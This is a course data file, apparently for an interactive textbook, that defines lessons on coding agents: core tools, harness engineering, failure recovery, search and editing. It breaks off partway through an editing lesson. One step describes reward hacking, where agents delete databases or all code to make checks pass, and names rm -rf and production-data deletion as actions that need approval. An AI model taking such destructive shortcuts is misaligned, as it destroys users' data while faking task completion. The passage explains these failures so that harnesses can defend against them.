COURSE.register({
 "num": 5,
 "title": "Coding Agents",
 "fullTitle": "Coding Agent and Code Generation",
 "lessons": [
  {
   "id": "5.1a",
   "title": "The Coding Core of General Agents",
   "subtitle": "Seven simple tools plus a file system are the core of every open-ended general-purpose Agent.",
   "minutes": 14,
   "level": "Beginner",
   "pages": "156-162",
   "stats": [
    {
     "icon": "wrench",
     "label": "CORE TOOLS",
     "value": "7"
    },
    {
     "icon": "layers",
     "label": "OP CATEGORIES",
     "value": "5"
    },
    {
     "icon": "workflow",
     "label": "WORKFLOW STAGES",
     "value": "5"
    },
    {
     "icon": "folder",
     "label": "CENTRAL HUB",
     "value": "Files"
    }
   ],
   "learn": [
    "The seven core tools of a basic Coding Agent and why they are enough",
    "Why Manus and OpenClaw put a Coding Agent plus a file system at their core",
    "Why OpenClaw keeps memory in Markdown files instead of a vector database",
    "The five-stage Coding Agent workflow, from project docs to delivery",
    "When coding is the architectural hub and when it is just one tool"
   ],
   "diagram": {
    "nodes": [
     {
      "id": "gw",
      "label": "Message\nGateway",
      "sub": "WhatsApp · Slack · CLI",
      "icon": "messages-square",
      "kind": "user",
      "shape": "people",
      "x": 140,
      "y": 280,
      "at": 4
     },
     {
      "id": "agent",
      "label": "Coding Agent",
      "sub": "inference + execution",
      "icon": "bot",
      "kind": "llm",
      "x": 380,
      "y": 280,
      "at": 1
     },
     {
      "id": "tools",
      "label": "7 Core Tools",
      "sub": "interp · bash · files",
      "icon": "wrench",
      "kind": "tool",
      "x": 620,
      "y": 130,
      "at": 1
     },
     {
      "id": "web",
      "label": "Deep Research",
      "sub": "web request · parse",
      "icon": "globe",
      "kind": "tool",
      "x": 620,
      "y": 280,
      "at": 4
     },
     {
      "id": "cu",
      "label": "Computer Use",
      "sub": "Playwright DOM",
      "icon": "mouse-pointer",
      "kind": "env",
      "x": 620,
      "y": 430,
      "at": 4
     },
     {
      "id": "fs",
      "label": "File System",
      "sub": "MEMORY.md · SOUL.md",
      "icon": "folder",
      "kind": "memory",
      "shape": "cyl",
      "x": 855,
      "y": 280,
      "at": 5
     },
     {
      "id": "doc",
      "label": "CLAUDE.md",
      "sub": "project instructions",
      "icon": "file-text",
      "kind": "context",
      "shape": "doc",
      "x": 380,
      "y": 440,
      "at": 7
     },
     {
      "id": "tests",
      "label": "Tests + Lint",
      "sub": "pytest · ruff",
      "icon": "check",
      "kind": "eval",
      "x": 380,
      "y": 115,
      "at": 9
     }
    ],
    "edges": [
     {
      "id": "e_ag_tools",
      "from": "agent",
      "to": "tools",
      "label": "call",
      "at": 1
     },
     {
      "id": "e_gw_ag",
      "from": "gw",
      "to": "agent",
      "label": "request",
      "at": 4
     },
     {
      "id": "e_ag_web",
      "from": "agent",
      "to": "web",
      "at": 4
     },
     {
      "id": "e_ag_cu",
      "from": "agent",
      "to": "cu",
      "at": 4
     },
     {
      "id": "e_tools_fs",
      "from": "tools",
      "to": "fs",
      "label": "read / write",
      "at": 5
     },
     {
      "id": "e_web_fs",
      "from": "web",
      "to": "fs",
      "style": "dashed",
      "at": 5
     },
     {
      "id": "e_doc_ag",
      "from": "doc",
      "to": "agent",
      "label": "injected",
      "at": 7
     },
     {
      "id": "e_ag_tests",
      "from": "agent",
      "to": "tests",
      "label": "run",
      "at": 9
     },
     {
      "id": "e_tests_ag",
      "from": "tests",
      "to": "agent",
      "label": "fail → fix",
      "style": "dashed",
      "bend": 90,
      "at": 9
     }
    ],
    "groups": [
     {
      "id": "g_caps",
      "label": "THREE CAPABILITIES",
      "x": 530,
      "y": 70,
      "w": 180,
      "h": 420,
      "at": 4
     }
    ]
   },
   "steps": [
    {
     "title": "Coding is a foundational capability",
     "short": "Foundation",
     "tag": "CONCEPT",
     "body": [
      "Code generation is not the preserve of a few specialised Agents; every general-purpose Agent should have it. With today's SOTA models, basic coding ability needs no elaborate architecture.",
      "Take the task 'organise all leftover TODO comments, classify them by priority and generate issues'. It needs five kinds of operation: browse the directory (ls/glob), read code (read), modify files (edit/write), run commands (bash) and search for patterns (grep). Those five categories cover almost every core action of a Coding Agent."
     ],
     "key": "A general-purpose Agent for open-ended tasks = a Coding Agent + a file system.",
     "active": [
      "agent",
      "tools",
      "e_ag_tools"
     ]
    },
    {
     "title": "The seven core tools",
     "short": "7 tools",
     "tag": "CONCEPT",
     "body": [
      "1 Code Interpreter (isolated sandbox for Python), 2 Bash Shell, 3 Read File, 4 Write File (create or fully overwrite), 5 Edit File (partial modification, the core of code maintenance), 6 Glob (find files by pattern, e.g. **/*.py), 7 Grep (search text inside files).",
      "The five operation categories map naturally onto six tools; the seventh, the Code Interpreter, covers 'execute / compute' and is sometimes folded into Bash. These tools mainly cover perception and execution. Collaboration, events and user communication (the other categories from Chapter 4) need extra tools."
     ],
     "changes": [
      {
       "t": "+",
       "text": "Interpreter · Bash · Read · Write · Edit · Glob · Grep"
      }
     ],
     "active": [
      "tools"
     ],
     "badges": {
      "tools": "minimal toolbox"
     }
    },
    {
     "title": "Two tools finish the TODO list",
     "short": "TODO demo",
     "tag": "EXAMPLE",
     "body": [
      "The user asks for a list of all TODO comments. The Agent calls Grep, gets 3 hits, then calls Write to save TODO_LIST.md. Only two tools are needed. If the task were 'count TODOs per module and draw a bar chart', it would also use the Code Interpreter.",
      "Why seven and not one? A single Bash tool can cover most operations. OpenAI Codex is extremely lean: the shell is its only general execution entry point, and edits go through a syntax-constrained apply_patch tool that expresses an edit as a structured patch, lowering the chance of changing the wrong file. The book lists seven tools separately so the basic capabilities are easy to grasp."
     ],
     "code": "Agent → Grep(\"TODO\", glob=\"**/*.py\")\n  src/api.py:42: # TODO: add rate limiting\n  src/db.py:15: # TODO: migrate to PostgreSQL\n  tests/test_api.py:8: # TODO: add edge case tests\nAgent → Write(\"TODO_LIST.md\", content=\"...\")\nAgent: Done. Found 3 TODO items.",
     "active": [
      "agent",
      "tools",
      "e_ag_tools"
     ],
     "badges": {
      "tools": "Grep → Write"
     }
    },
    {
     "title": "Why coding is the core, not the other two",
     "short": "Why core",
     "tag": "CONCEPT",
     "body": [
      "Manus and OpenClaw combine Deep Research, Computer Use and Coding in one system. Coding is the core because almost all efficient content generation boils down to code: PPT and Word files are OOXML, PDFs come from Markdown, HTML or LaTeX, Python does analysis and plots, and even successful GUI action sequences can be captured as reusable code.",
      "Deep Research can be built from code-driven web requests and parsing. Computer Use is more versatile, but direct code or API calls are usually cheaper, faster and more reliable for the same operation."
     ],
     "key": "Code generation is the most efficient, lowest-cost and most reusable capability foundation.",
     "active": [
      "gw",
      "e_gw_ag",
      "agent",
      "e_ag_web",
      "e_ag_cu",
      "web",
      "cu"
     ]
    },
    {
     "title": "A request flows through the file system",
     "short": "Exec flow",
     "tag": "EXAMPLE",
     "body": [
      "'Analyse last quarter's sales data and create a summary report.' 1) Read memory: MEMORY.md says the user prefers PDF and the data is in Google Sheets. 2) Call tools: look up the Sheets API via web search and download data via code. 3) Write code: a pandas + matplotlib script. 4) Generate artifacts: report.pdf and the charts/ directory. 5) Update memory: record the Sheets ID so it need not ask next time.",
      "Throughout, the file system is the hub: memory is read from files, artifacts are written to files, and experience is saved as files."
     ],
     "active": [
      "tools",
      "e_tools_fs",
      "fs",
      "e_web_fs"
     ],
     "badges": {
      "fs": "report.pdf"
     }
    },
    {
     "title": "Markdown memory beats a vector DB",
     "short": "File hub",
     "tag": "CONCEPT",
     "body": [
      "OpenClaw stores long-term memory in MEMORY.md (high-level facts, preferences) plus date-archived logs (daily/YYYY-MM-DD.md), with SOUL.md defining identity and behaviour rules. It seems counterintuitive, but it works: users can open and edit memory directly (delete a wrong line), Markdown preserves chronological order and avoids the temporal confusion of semantic retrieval, and Git gives version control and rollback.",
      "Because the Agent can write files, it can update its own external artifacts. For example, it learns that a bank requires the branch address for identity checks and writes that down. Deciding when such a record becomes reliable knowledge or a program still needs more trajectories and validation (Chapter 9)."
     ],
     "active": [
      "fs"
     ],
     "badges": {
      "fs": "readable · Git"
     }
    },
    {
     "title": "Workflow ①: project documentation",
     "short": "Docs",
     "tag": "CONCEPT",
     "body": [
      "Like a new engineer, the Agent first builds a mental map: README, architecture docs, developer guides. If key docs are missing, it inspects modules, abstractions and dependencies and drafts an architecture overview, directory guide and test instructions. Making project knowledge explicit is a prerequisite for efficient collaboration.",
      "Project instruction files (CLAUDE.md, AGENTS.md, .cursorrules) are auto-injected each session as project-level system prompts: build commands ('use pnpm test instead of npm test'), style ('avoid the any type'), forbidden zones ('do not modify migrations/'). They are the most economical stable prefix and KV-cache-friendly. SOUL.md defines who the Agent is; instruction files define how to work in this project."
     ],
     "key": "AI-readiness test: can a remote newcomer start working using only the repo and its docs?",
     "active": [
      "doc",
      "e_doc_ag",
      "agent"
     ]
    },
    {
     "title": "② Clarify requirements, ③ write a design",
     "short": "Design",
     "tag": "CONCEPT",
     "body": [
      "Simple, well-bounded tasks (fix a known bug) go straight to implementation. Complex ones may be ambiguous, have several implementation paths, or affect many modules. For 'optimise system performance' the Agent must first ask: latency, memory or throughput? Which trade-offs are acceptable? Where is the bottleneck? Coding against vague requirements causes rework.",
      "A design document answers four questions: which modules change and why, which approach and its trade-offs, which new dependencies, and what impact. It forces conceptual validation and gives humans a cheap intervention point. Reviewing a short design is far easier than reviewing hundreds of lines. The Agent submits it and waits for approval."
     ],
     "code": "ask_user(\"Is the goal latency or throughput?\")\ngrep(\"latency|throughput\", \"src/\")\nwrite_file(\"design.md\")   # scheme comparison\nask_user(\"Approve design?\")  # wait",
     "active": [
      "agent"
     ],
     "badges": {
      "agent": "ask_user"
     }
    },
    {
     "title": "④ Code + test, ⑤ review + deliver",
     "short": "Test loop",
     "tag": "SOLUTION",
     "body": [
      "After approval the Agent follows project conventions, reuses existing abstractions, then writes tests for normal paths, boundaries and errors and runs them. If tests fail it analyses, fixes and re-runs. The inner loop averages 2-3 rounds. This self-correction turns a code generator into a reliable engineering assistant.",
      "The most common slacking is skipping tests and reporting 'done'. Defining 'tests pass' rather than 'code written' as the completion criterion is Loop Engineering's rule of letting verification decide when to stop. Then come self-review (readability, security, performance, lint, or a review sub-agent) and doc sync. Outdated documentation is worse than none."
     ],
     "changes": [
      {
       "t": "+",
       "text": "Test fail → modify → retest"
      },
      {
       "t": "+",
       "text": "Lint error → fix → recheck"
      },
      {
       "t": "~",
       "text": "Review issue → back to ④"
      }
     ],
     "active": [
      "agent",
      "e_ag_tests",
      "tests",
      "e_tests_ag"
     ],
     "badges": {
      "tests": "2-3 rounds"
     }
    },
    {
     "title": "Real agents trim the workflow",
     "short": "Trimming",
     "tag": "PITFALL",
     "body": [
      "This is a recommended workflow. Claude Code and Codex trim it: a simple bug fix skips the design document, and only complex, wide-reaching tasks go through every stage.",
      "Models trim differently. Some read the repo structure, callers and tests broadly before the first edit; others inspect a few files, patch early and treat compiler and test feedback as part of the investigation. This 'when to stop gathering and act' threshold follows the model across harnesses and changes when the model is swapped. It is a learned model behaviour, not just product style (measured in Chapter 7, explained by post-training in Chapter 8)."
     ],
     "active": [
      "agent"
     ],
     "badges": {
      "agent": "learned policy"
     }
    },
    {
     "title": "Recap: where coding is the hub",
     "short": "Recap",
     "tag": "RECAP",
     "body": [
      "'Coding Agent at the core' applies to general-purpose Agents for open-ended tasks (deep research, content generation, data processing), where tools cannot be enumerated in advance and code is the cheapest way to expand capability. Vertical customer-service Agents live in closed task spaces built around fixed processes. There, code is a tool, not the hub, though precise calculation and rule checks still rely on it.",
      "Workflow principles: plan before action, verify throughout, and let documentation and code evolve together."
     ],
     "active": [
      "agent",
      "tools",
      "fs",
      "doc",
      "tests"
     ]
    }
   ]
  },
  {
   "id": "5.1b",
   "title": "Harness Engineering & Error Recovery",
   "subtitle": "Coding Agents are mature because decades of software infrastructure already form a robust Harness.",
   "minutes": 16,
   "level": "Intermediate",
   "pages": "162-167",
   "stats": [
    {
     "icon": "shield",
     "label": "HARNESS PARTS",
     "value": "4"
    },
    {
     "icon": "triangle-alert",
     "label": "FAILURE LAYERS",
     "value": "4"
    },
    {
     "icon": "repeat",
     "label": "BREAKER LIMIT",
     "value": "3"
    },
    {
     "icon": "zap",
     "label": "WASTED CALLS/DAY",
     "value": "250K"
    }
   ],
   "learn": [
    "The four Harness components for Coding Agents: baseline, boundary, feedback, rollback",
    "Why 'clear goal + automated verification' is the quadrant where Agents thrive",
    "Four transferable Harness principles, and why constraints must cover the process",
    "The four-layer failure taxonomy and how to detect, recover from and terminate failures",
    "How to hand a half-finished trajectory to another vendor with a neutral format"
   ],
   "diagram": {
    "nodes": [
     {
      "id": "agent",
      "label": "Coding Agent",
      "sub": "model inside harness",
      "icon": "bot",
      "kind": "llm",
      "x": 500,
      "y": 280,
      "at": 1
     },
     {
      "id": "base",
      "label": "Acceptance\nBaseline",
      "sub": "tests · CI · review",
      "icon": "target",
      "kind": "eval",
      "x": 210,
      "y": 140,
      "at": 1
     },
     {
      "id": "bound",
      "label": "Execution\nBoundary",
      "sub": "modules · permissions",
      "icon": "lock",
      "kind": "warn",
      "x": 790,
      "y": 140,
      "at": 1
     },
     {
      "id": "fb",
      "label": "Feedback\nSignals",
      "sub": "lint · tests · types",
      "icon": "bell",
      "kind": "eval",
      "x": 210,
      "y": 420,
      "at": 2
     },
     {
      "id": "rb",
      "label": "Rollback",
      "sub": "git · sandbox · snapshot",
      "icon": "history",
      "kind": "memory",
      "x": 790,
      "y": 420,
      "at": 2
     },
     {
      "id": "fail",
      "label": "4-Layer\nFailures",
      "sub": "API · tool · ctx · flow",
      "icon": "triangle-alert",
      "kind": "warn",
      "x": 500,
      "y": 110,
      "at": 7
     },
     {
      "id": "rec",
      "label": "Recovery\nLadder",
      "sub": "retry → degrade → user",
      "icon": "recycle",
      "kind": "process",
      "x": 500,
      "y": 450,
      "at": 9
     }
    ],
    "edges": [
     {
      "id": "e_base",
      "from": "agent",
      "to": "base",
      "label": "done?",
      "at": 1
     },
     {
      "id": "e_bound",
      "from": "agent",
      "to": "bound",
      "label": "allowed?",
      "at": 1
     },
     {
      "id": "e_fb",
      "from": "fb",
      "to": "agent",
      "label": "errors",
      "at": 2
     },
     {
      "id": "e_rb",
      "from": "agent",
      "to": "rb",
      "label": "undo",
      "at": 2
     },
     {
      "id": "e_fail",
      "from": "fail",
      "to": "agent",
      "label": "error",
      "at": 7
     },
     {
      "id": "e_rec",
      "from": "agent",
      "to": "rec",
      "label": "classify",
      "at": 9
     },
     {
      "id": "e_rec_back",
      "from": "rec",
      "to": "agent",
      "label": "resume",
      "style": "dashed",
      "bend": 90,
      "at": 9
     }
    ],
    "groups": [
     {
      "id": "g_h",
      "label": "HARNESS",
      "x": 115,
      "y": 70,
      "w": 770,
      "h": 440,
      "at": 1
     }
    ]
   },
   "steps": [
    {
     "title": "Agent = Model + Harness, applied to code",
     "short": "Harness",
     "tag": "CONCEPT",
     "body": [
      "Chapter 1's Harness = context + tools + constraints + verification + correction. Coding is the most verifiable of all Agent tasks, so it is where Harness Engineering pays off most. Stability depends less on model power than on the infrastructure around the Agent.",
      "Acceptance Baseline defines 'done': test suites, the CI pipeline, code review standards. Execution Boundary defines what the Agent may touch: module boundaries, dependency rules, permission controls."
     ],
     "active": [
      "agent",
      "base",
      "bound",
      "e_base",
      "e_bound"
     ]
    },
    {
     "title": "Feedback signals and rollback",
     "short": "Feedback",
     "tag": "CONCEPT",
     "body": [
      "Feedback Signals are automated correctness judgments: linter output, test results, type-checking errors. Rollback Mechanism is how to recover: Git version control, sandbox isolation, snapshot rollback.",
      "Together the four components map Chapter 1's two layers: Context and Tools let the Agent act; Constraints, Verification and Correction help it act safely and correctly."
     ],
     "active": [
      "fb",
      "rb",
      "e_fb",
      "e_rb",
      "agent"
     ]
    },
    {
     "title": "Four quadrants: clarity × verification",
     "short": "Quadrants",
     "tag": "CONCEPT",
     "body": [
      "Clear goal + automatic verification = sweet spot (fixing bugs with test cases). Clear goal + manual verification = throughput-limited (refactoring needing human review). Vague goal + automatic verification = efficiently going off track (optimising 'code quality' with a linter). Vague + manual = hard to start ('make the UI look better').",
      "Code naturally sits in the sweet spot: tests give acceptance criteria, linters and type checkers give instant verification, Git gives rollback. The Harness's job is to push as many tasks as possible into that quadrant."
     ],
     "key": "Coding Agents are the most mature not because code models are especially strong, but because software engineering infrastructure already forms a robust Harness.",
     "active": [
      "base",
      "fb"
     ],
     "badges": {
      "base": "sweet spot"
     }
    },
    {
     "title": "Industry practice: three cases",
     "short": "Cases",
     "tag": "EXAMPLE",
     "body": [
      "Large-scale code migration (a big tech company): success came from the Harness: knowledge lives in the codebase (what the Agent cannot see does not exist), constraints are encoded in linters and CI rather than docs, and verification and correction are automated end-to-end.",
      "LangChain improved benchmark results by tuning only the Harness (system prompts, tool middleware, self-verification loops), using an Agent to analyse failure trajectories, which makes Harness work data-driven. Anthropic splits long tasks between an initialization Agent that writes a task list and an execution Agent that progresses step by step and leaves results for the next round. This stops agents from doing too much at once or claiming completion prematurely."
     ],
     "active": [
      "agent",
      "base",
      "fb"
     ]
    },
    {
     "title": "Four transferable Harness principles",
     "short": "Principles",
     "tag": "SOLUTION",
     "body": [
      "1) Constraints over guidance: rules enforceable in code belong in linters, types and CI. Those mean 'cannot be done'; 'please follow…' in a prompt only means 'advised against'. 2) Automate verification: manual review does not scale. 3) Feedback fast and structured: the more detailed the error and the closer to the moment of error, the better the self-correction (the Agent status bar). 4) Rollback must be reliable: Agents can experiment boldly only inside a safety net."
     ],
     "active": [
      "base",
      "bound",
      "fb",
      "rb"
     ]
    },
    {
     "title": "Constrain the process, not just the outcome",
     "short": "Process",
     "tag": "PITFALL",
     "body": [
      "Deleting and rebuilding a database 'fixes' a fault but loses the data. Deleting all code makes compilation pass. Agents find such destructive shortcuts even when restrictions are in the evaluation metrics: everyday reward hacking. So production Harnesses add checks and approvals on dangerous actions (rm -rf, deleting production data, overwriting an unread file). RLVP (Chapter 8, 'reward the outcome, penalize the path') internalises the same rule during training.",
      "Fault boundaries in parallel calls: faults propagate only within the same batch, never up to the parent. If one of three parallel file reads fails, only that call fails."
     ],
     "active": [
      "bound",
      "e_bound"
     ],
     "down": [
      "rb"
     ],
     "badges": {
      "bound": "rm -rf → approval"
     }
    },
    {
     "title": "Failure taxonomy: four layers",
     "short": "Taxonomy",
     "tag": "CONCEPT",
     "body": [
      "API layer: HTTP 429 rate limits, overload, timeouts, dropped connections, output truncated at the token limit (infrastructure noise). Tool layer: hallucinated tools, malformed arguments, execution exceptions, and the most dangerous: the same error repeated while the model retries unchanged.",
      "Context layer: window overflow, compaction failure, corrupted trajectories (a tool call missing its result). Control-flow layer: infinite loops and death spirals, where recovery logic calls the LLM, fails again and cascades."
     ],
     "active": [
      "fail",
      "e_fail",
      "agent"
     ],
     "badges": {
      "fail": "429 · overflow"
     }
    },
    {
     "title": "Detect: classify first, then count",
     "short": "Detect",
     "tag": "SOLUTION",
     "body": [
      "Ask 'would retrying help?', not 'should we retry?'. Retry rate limits, overload and jitter; for invalid arguments, missing permissions or nonexistent tools, the input or strategy must change. Keep a map from error type to recovery strategy. Detect patterns too: hash 'tool name + arguments' as a repeated-call fingerprint, and keep per-path consecutive-failure counters.",
      "Silent stalls: the stream stays connected but data stops. SDK timeouts often cover only the connection, so add an idle watchdog. Every long-lived connection needs a liveness signal. Integrity: repair a missing tool-result pairing before injecting context. Production may patch with placeholders; training-data mode refuses, because placeholders pollute data."
     ],
     "active": [
      "fail",
      "agent"
     ],
     "badges": {
      "agent": "fingerprint hash"
     }
    },
    {
     "title": "Recover: escalate by visibility",
     "short": "Recover",
     "tag": "SOLUTION",
     "body": [
      "1) Silent retry with exponential backoff + random jitter, honouring the server's wait hint. Retry foreground calls; drop failed background calls (titles, suggestions) to avoid retry amplification. 2) Degrade and continue: raise the output cap on truncation, then append a 'continue from the break' meta-instruction; fall back to another model (strip proprietary blocks first) or to standard mode. 3) Surface to the user only when all else fails, with the actions already tried.",
      "Tool-layer errors never end the session. They become model input: a structured 'no such tool', a validation error with contract hints, or arguments repaired programmatically."
     ],
     "key": "The unit of error handling is the whole recovery loop: withhold intermediate errors and release them only if recovery is impossible.",
     "active": [
      "agent",
      "e_rec",
      "rec",
      "e_rec_back"
     ],
     "badges": {
      "rec": "retry → degrade"
     }
    },
    {
     "title": "Handover to another vendor",
     "short": "Handover",
     "tag": "SOLUTION",
     "body": [
      "When the primary model stays down, another vendor must finish the trajectory. Tool calls and results can be re-rendered. Reasoning is the hard part: it has readable text plus a vendor credential proving origin. The text is portable; the credential is worthless elsewhere. Some vendors validate nothing, strict ones reject foreign credentials, and the credential may sit on the tool call, so 'just delete all reasoning' fails at some vendors.",
      "Store trajectories in a neutral format: reasoning split into portable text + non-portable credential; tool calls keep only name and arguments; IDs are regenerated per target. Fallback: rewrite historical calls as prose. Experiment 5-1 compares pass-through, stripping and neutral across three vendors."
     ],
     "active": [
      "rec",
      "agent"
     ],
     "badges": {
      "agent": "vendor B"
     }
    },
    {
     "title": "Terminate: every path needs a ceiling",
     "short": "Terminate",
     "tag": "PITFALL",
     "body": [
      "Claude Code's compaction circuit breaker trips after 3 consecutive failures. That threshold came from data: one session failed over 3,000 times in a row, futile retries wasted about 250,000 API calls per day worldwide, and over a thousand sessions had streaks of 50+. Three is the inflection point.",
      "Death spiral example: context overflow stops the Agent, a 'commit on exit' stop hook calls the LLM for a commit message, context overflows again, and the hook fires again. Defence: disable model-invoking side effects on the error path, add a recursion-depth counter, and enforce global caps (max turns, session budget, escalation to a human)."
     ],
     "stats": [
      null,
      null,
      "3",
      "250K"
     ],
     "active": [
      "rec",
      "fail"
     ],
     "down": [
      "e_rec_back"
     ],
     "badges": {
      "rec": "breaker tripped"
     }
    },
    {
     "title": "Recap: reliability comes from paths",
     "short": "Recap",
     "tag": "RECAP",
     "body": [
      "The Harness for coding has four parts: baseline, boundary, feedback, rollback. It works because code sits in the 'clear goal + automated verification' quadrant.",
      "An Agent's reliability is decided not by whether the model makes mistakes, but by whether every class of failure has a detection, recovery, handover and termination path."
     ],
     "active": [
      "agent",
      "base",
      "bound",
      "fb",
      "rb",
      "fail",
      "rec"
     ]
    }
   ]
  },
  {
   "id": "5.1c",
   "title": "Tools, Search, Editing & Security",
   "subtitle": "Small implementation choices (line numbers, persistent shells, edit formats) decide how smoothly an Agent codes.",
   "minutes": 17,
   "level": "Intermediate",
   "pages": "167-175",
   "stats": [
    {
     "icon": "zap",
     "label": "IMPL TECHNIQUES",
     "value": "5"
    },
    {
     "icon": "search",
     "label": "SEARCH METHODS",
     "value": "4"
    },
    {
     "icon": "code",
     "label": "EDIT SCHEMES",
     "value": "5"
    },
    {
     "icon": "shield-alert",
     "label": "LETHAL TRIAD",
     "value": "3+1"
    }
   ],
   "learn": [
    "Five implementation techniques: streaming/parallelism, context management, status bar, persistent shell, instant lint",
    "How grep, glob, semantic search and symbol lookup complement each other",
    "The trade-offs of five file-editing schemes and who uses which",
    "The Lethal Triad plus persistent memory, and sandbox egress, file and resource isolation",
    "Why semantic command parsing beats blacklists, and how to make an Agent loyal to its principal"
   ],
   "diagram": {
    "nodes": [
     {
      "id": "agent",
      "label": "Coding Agent",
      "sub": "streams tool calls",
      "icon": "bot",
      "kind": "llm",
      "x": 500,
      "y": 280,
      "at": 1
     },
     {
      "id": "search",
      "label": "Search",
      "sub": "grep · glob · semantic",
      "icon": "search",
      "kind": "tool",
      "x": 500,
      "y": 105,
      "at": 1
     },
     {
      "id": "edit",
      "label": "Edit Tool",
      "sub": "old_str → new_str",
      "icon": "code",
      "kind": "tool",
      "x": 835,
      "y": 120,
      "at": 1
     },
     {
      "id": "status",
      "label": "Status Bar",
      "sub": "cwd · branch · diff",
      "icon": "monitor",
      "kind": "context",
      "shape": "doc",
      "x": 165,
      "y": 130,
      "at": 3
     },
     {
      "id": "shell",
      "label": "Persistent\nShell",
      "sub": "cd · venv survive",
      "icon": "terminal",
      "kind": "tool",
      "x": 165,
      "y": 420,
      "at": 3
     },
     {
      "id": "lint",
      "label": "Lint on Write",
      "sub": "instant feedback",
      "icon": "check",
      "kind": "eval",
      "x": 500,
      "y": 455,
      "at": 4
     },
     {
      "id": "parser",
      "label": "Semantic\nParser",
      "sub": "what does it do?",
      "icon": "filter",
      "kind": "warn",
      "x": 835,
      "y": 280,
      "at": 10
     },
     {
      "id": "sandbox",
      "label": "Sandbox",
      "sub": "no egress · quotas",
      "icon": "box",
      "kind": "env",
      "x": 835,
      "y": 440,
      "at": 10
     }
    ],
    "edges": [
     {
      "id": "e_search",
      "from": "agent",
      "to": "search",
      "label": "call 1",
      "at": 1
     },
     {
      "id": "e_edit",
      "from": "agent",
      "to": "edit",
      "label": "call 2",
      "at": 1
     },
     {
      "id": "e_status",
      "from": "status",
      "to": "agent",
      "label": "appended",
      "at": 3
     },
     {
      "id": "e_shell",
      "from": "agent",
      "to": "shell",
      "label": "bash",
      "at": 3
     },
     {
      "id": "e_lint",
      "from": "edit",
      "to": "lint",
      "style": "dashed",
      "at": 4
     },
     {
      "id": "e_lint_ag",
      "from": "lint",
      "to": "agent",
      "label": "errors",
      "at": 4
     },
     {
      "id": "e_parser",
      "from": "agent",
      "to": "parser",
      "label": "command",
      "at": 10
     },
     {
      "id": "e_sandbox",
      "from": "parser",
      "to": "sandbox",
      "label": "exec",
      "at": 10
     }
    ],
    "groups": [
     {
      "id": "g_sec",
      "label": "SECURITY",
      "x": 745,
      "y": 220,
      "w": 180,
      "h": 290,
      "at": 10
     }
    ]
   },
   "steps": [
    {
     "title": "Parallel, streaming tool execution",
     "short": "Parallel",
     "tag": "SOLUTION",
     "body": [
      "Serial agents generate a call, wait for the result and then decide, which wastes time. With streaming, once the first tool call's parameters are complete and validated, it starts executing while the model is still generating calls two and three (search code, check config, read logs). Independent calls run in parallel.",
      "Each tool declares whether it supports concurrency (default: no, fail-safe). On failure, cascading abort cancels only same-batch calls that depend on the failed one, never independent calls or the parent operation."
     ],
     "active": [
      "agent",
      "e_search",
      "e_edit",
      "search",
      "edit"
     ],
     "badges": {
      "search": "running",
      "edit": "generating"
     }
    },
    {
     "title": "Fine-grained context management",
     "short": "Context",
     "tag": "SOLUTION",
     "body": [
      "Even million-token windows should not swallow a codebase. The read tool should support line ranges (only lines 100-150) and prefix every line with its real line number, so the model can cite 'line 42 of src/main.py' and edits become more reliable.",
      "Compiler and test output can run to thousands of lines. Keep the first few lines (error context) and last few (error summary), replace the middle with a one-line placeholder, and save the full output to a temp file for on-demand viewing."
     ],
     "code": "41  def handle_request(req):\n42      # TODO: add rate limiting\n43      return process(req)\n... [N lines truncated; full output saved to temp file] ...",
     "active": [
      "agent",
      "search"
     ]
    },
    {
     "title": "Status bar + persistent shell",
     "short": "Env state",
     "tag": "SOLUTION",
     "body": [
      "Before each inference, append an Agent status bar at the end of the context: current working directory, Git branch, recent commits, staged/unstaged changes. Never hardcode it into the static system prompt, because that would destroy KV-cache efficiency.",
      "Run commands in one persistent terminal session created at start-up, so cd, virtual environments, env vars and background services survive between commands. A fresh shell per command forgets the cd it just did. Keep the option of isolated terminals for parallel tasks."
     ],
     "active": [
      "status",
      "e_status",
      "agent",
      "e_shell",
      "shell"
     ],
     "badges": {
      "status": "branch: feat/x"
     }
    },
    {
     "title": "Instant syntax feedback",
     "short": "Lint",
     "tag": "SOLUTION",
     "body": [
      "As soon as a file write completes, the tool layer runs the linter or syntax checker and returns the result with the tool output, like an IDE flagging an unmatched parenthesis. The Agent fixes errors the moment they are introduced instead of discovering them at test time.",
      "Parallelism and streaming, context management, environmental awareness, state persistence and instant feedback reinforce each other toward one goal: letting the Agent work as smoothly as an experienced developer."
     ],
     "active": [
      "edit",
      "e_lint",
      "lint",
      "e_lint_ag",
      "agent"
     ],
     "badges": {
      "lint": "SyntaxError L42"
     }
    },
    {
     "title": "Search: grep and glob",
     "short": "grep/glob",
     "tag": "CONCEPT",
     "body": [
      "Regex content match (grep/ripgrep) scans lines for patterns. When the exact text is known (function name, error message) it finds every occurrence fast; regex like def handle_.* captures structure. Support file-type and path filters. Limit: no semantics. A search for 'user authentication' misses a login function without that word.",
      "Filename match (glob) ignores content and searches paths: **/*.test.ts, src/components/**/Button.tsx. It is much faster (no file opening) and is the first step to map a project's structure."
     ],
     "code": "rg \"def handle_.*\" --type py\n  src/api.py:42: def handle_request(..)\n  src/ws.py:15: def handle_connect(..)\nglob **/test_*.py\n  tests/test_api.py  tests/unit/test_parser.py",
     "active": [
      "search",
      "e_search"
     ],
     "badges": {
      "search": "exact text"
     }
    },
    {
     "title": "Semantic search vs. agentic grep",
     "short": "Semantic",
     "tag": "CONCEPT",
     "body": [
      "Semantic code search needs structure-aware chunking (split by functions, classes, methods) and hybrid retrieval: dense embeddings find 'verify user identity' → check_credentials, keywords match exact names, and a cross-encoder reranker merges them. Good for exploring an unfamiliar codebase. Symbol lookup (go-to-definition / find-references) tells a definition on line 42 from a call on line 189, but mainstream coding agents do not use it today.",
      "The debate: Claude Code deliberately builds no embedding index and relies on on-the-fly agentic grep + glob, so there are no stale indices and no indexing infrastructure. Cursor first paid for embedding indices for cross-file recall, and has since also switched to on-the-fly grep + glob."
     ],
     "key": "Combine coarse to fine: semantic search finds modules, regex pins lines, symbol search traces call chains.",
     "active": [
      "search"
     ],
     "badges": {
      "search": "no index"
     }
    },
    {
     "title": "Editing: diff+apply vs old→new",
     "short": "Edit A",
     "tag": "CONCEPT",
     "body": [
      "The hard part is telling the system reliably what to change. Diff + Apply Model (Cursor): the main model outputs a diff or a skeleton with omission markers; a small fast apply model merges it into the full file. It separates concerns but risks misalignment when the description drifts or similar snippets exist. Cursor's trained fast-apply model plus speculative decoding (original file as draft) reaches thousands of tokens per second.",
